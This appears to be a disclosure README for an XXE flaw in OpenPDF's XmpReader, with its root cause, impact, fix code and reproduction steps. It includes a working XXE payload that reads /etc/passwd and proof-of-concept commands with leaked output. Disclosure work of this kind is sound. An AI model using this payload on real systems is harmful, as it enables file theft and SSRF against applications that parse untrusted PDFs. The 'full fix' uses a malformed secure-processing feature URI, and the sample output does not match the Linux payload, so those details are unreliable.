# OpenPDF XmpReader XXE Vulnerability (CWE-611)

[![CWE-611](https://img.shields.io/badge/CWE-611-red)](https://cwe.mitre.org/data/definitions/611.html)
[![CVSS 7.5](https://img.shields.io/badge/CVSS_v3.1-7.5_High-orange)](https://nvd.nist.gov/vuln-metrics/cvss/v3-calculator?vector=AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N)

> **Status**: CVE Pending | **Disclosure**: Coordinated (not yet public)

## Vulnerability Summary

| Field | Value |
|-------|-------|
| **Product** | OpenPDF (`com.github.librepdf:openpdf`) |
| **Affected Versions** | <= 1.3.43 (all versions to date, also <= 3.0.3) |
| **Component** | `com.lowagie.text.xml.xmp.XmpReader` |
| **Type** | XML External Entity Injection (XXE) |
| **CWE** | CWE-611: Improper Restriction of XML External Entity Reference |
| **CVSS v3.1** | 7.5 (High) — AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N |
| **Attack Vector** | Malicious PDF file with crafted XMP metadata |

## Root Cause

`XmpReader` uses `DocumentBuilderFactory` (DOM parser) to parse XMP metadata embedded in PDF files. The current XXE protection is **incomplete** — only `setEntityResolver()` is called, without the critical `setFeature()` protections required by the [OWASP XXE Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html).

### Vulnerable Code (decompiled from `openpdf-1.3.43.jar`)

```java
// Current code in XmpReader — INCOMPLETE XXE protection
DocumentBuilderFactory fact = DocumentBuilderFactory.newInstance();
fact.setNamespaceAware(true);          // ✅ Set
DocumentBuilder db = fact.newDocumentBuilder();
db.setEntityResolver((publicId, systemId) -> new InputSource(new StringReader("")));  // ✅ Set
db.parse(inputStream);                // ❌ VULNERABLE: no setFeature() calls
```

### Missing Protections

| Protection | Required | Status |
|------------|----------|--------|
| `setFeature("http://apache.org/xml/features/disallow-doctype-decl", true)` | **Critical** | ❌ **NOT called** |
| `setFeature("http://javax/xml/XMLConstants/FEATURE_SECURE_PROCESSING", true)` | Required | ❌ **NOT called** |
| `setXIncludeAware(false)` | Recommended | ❌ **NOT called** |

### Why `setEntityResolver()` Alone Is Insufficient

Per OWASP, relying solely on `setEntityResolver()` is **not sufficient** for DOM parsers:

1. **Parameter entity bypass** — Parameter entities are expanded during DTD processing, *before* `EntityResolver` is consulted
2. **JVM implementation variance** — Some JDK versions resolve entities before the `EntityResolver` callback
3. **XInclude bypass** — XInclude processing can bypass `EntityResolver` entirely
4. **Xerces internal paths** — Certain Xerces DTD processing paths bypass `EntityResolver`

## Relationship to Previous Fix

A previous XXE vulnerability was reported (GitHub Issue #999, fixed in v1.3.34), but **only the SAX parser path was fixed**. The DOM parser path (`XmpReader`) was **NOT included** in that fix.

| Aspect | Previous Fix (PR #1000) | This Vulnerability |
|--------|------------------------|-------------------|
| **Component** | `HtmlParser` / `XmlParser` / `TagMap` | `XmpReader` |
| **Parser** | SAX (`SAXParserFactory`) | DOM (`DocumentBuilderFactory`) |
| **Protection** | None → Added `setFeature()` | Only `setEntityResolver()` |
| **Status** | Fixed in v1.3.34 | **NOT FIXED** in v1.3.43 |

PR #1000 (commit `a72879c`) only modified 3 files: `TagMap.java`, `XmlParser.java`, `Events.java` — all SAX-based. **`XmpReader.java` was not modified.**

## Impact

- **File Disclosure** — Read arbitrary files (e.g., `/etc/passwd`, `C:\Windows\win.ini`, AWS credentials)
- **SSRF** — Access internal services and cloud metadata endpoints (`http://169.254.169.254/`)
- **Data Exfiltration** — OOB XXE via parameter entities to attacker-controlled server
- **DoS** — Entity expansion attacks (billion laughs)

### Affected Use Cases

Any application that uses OpenPDF to parse untrusted PDF files:
- Web applications accepting PDF uploads
- Document management systems
- Automated PDF processing pipelines
- Any code calling `PdfReader.getMetadata()` on untrusted input

## Reproduction

### Prerequisites

- Java JDK 8+ (tested on JDK 21)
- OpenPDF 1.3.43 JAR

### Step 1: Generate Malicious PDF

```bash
python3 poc_generator.py --linux
```

This creates `xxe_linux.pdf` with XMP metadata containing:

```xml
<?xpacket begin="" id="W5M0MpCehiHzreSzNTczkc9d"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<x:xmpmeta xmlns:x="adobe:ns:meta/">
  <rdf:RDF xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#">
    <rdf:Description rdf:about=""
      xmlns:dc="http://purl.org/dc/elements/1.1/">
      <dc:title>&xxe;</dc:title>
    </rdf:Description>
  </rdf:RDF>
</x:xmpmeta>
<?xpacket end="w"?>
```

### Step 2: Run PoC

```bash
javac -cp openpdf-1.3.43.jar XmpReaderXXEPoC.java
java -cp .:openpdf-1.3.43.jar XmpReaderXXEPoC
```

### Step 3: Observe XXE

**Test C** (no `setFeature` — simulates XmpReader's current config):

```
[!] XXE TRIGGERED! File contents leaked:
; for 16-bit app support
[fonts]
[extensions]
...
```

**Test B** (with `setFeature("disallow-doctype-decl", true)` — the fix):

```
[OK] Correctly rejected! Exception: SAXParseException
[OK] This is the protection XmpReader is MISSING!
```

## Bytecode Verification

Analysis of `XmpReader.class` from `openpdf-1.3.43.jar`:

| String | Found |
|--------|-------|
| `DocumentBuilderFactory` | ✅ |
| `setNamespaceAware` | ✅ |
| `setEntityResolver` | ✅ |
| `parse` | ✅ |
| `InputSource` | ✅ |
| `setFeature` | ❌ **NOT FOUND** |
| `disallow-doctype-decl` | ❌ **NOT FOUND** |
| `FEATURE_SECURE_PROCESSING` | ❌ **NOT FOUND** |
| `setXIncludeAware` | ❌ **NOT FOUND** |

## Fix Recommendation

### Full Fix (OWASP Compliant)

```java
DocumentBuilderFactory fact = DocumentBuilderFactory.newInstance();
fact.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
fact.setFeature("http://javax/xml/XMLConstants/FEATURE_SECURE_PROCESSING", true);
fact.setXIncludeAware(false);
fact.setNamespaceAware(true);
DocumentBuilder db = fact.newDocumentBuilder();
db.setEntityResolver((publicId, systemId) -> new InputSource(new StringReader("")));
db.parse(inputStream);
```

### Minimal Fix

Add this single line before `fact.newDocumentBuilder()`:

```java
fact.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
```

## Repository Structure

```
├── README.md                 # This file
├── VULNERABILITY.md          # Detailed technical analysis
├── XmpReaderXXEPoC.java      # Java PoC (standalone DOM parser test)
├── poc_generator.py           # Python script to generate malicious PDFs
├── evil.dtd                   # External DTD for OOB XXE exfiltration
├── xxe_linux.pdf              # File read PoC (Linux: /etc/passwd)
├── xxe_windows.pdf            # File read PoC (Windows: C:\Windows\win.ini)
├── xxe_ssrf.pdf               # SSRF PoC (cloud metadata endpoint)
└── xxe_oob.pdf                # OOB exfiltration PoC (parameter entities)
```

## References

- [OWASP XXE Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html)
- [CWE-611](https://cwe.mitre.org/data/definitions/611.html)
- [Previous OpenPDF XXE fix (SAX only)](https://github.com/LibrePDF/OpenPDF/pull/1000) — PR #1000, commit `a72879c`
- [OpenPDF Repository](https://github.com/LibrePDF/OpenPDF)

## Disclaimer

This proof of concept is provided for security research and coordinated vulnerability disclosure purposes only. Do not use this information to exploit systems without explicit authorization.
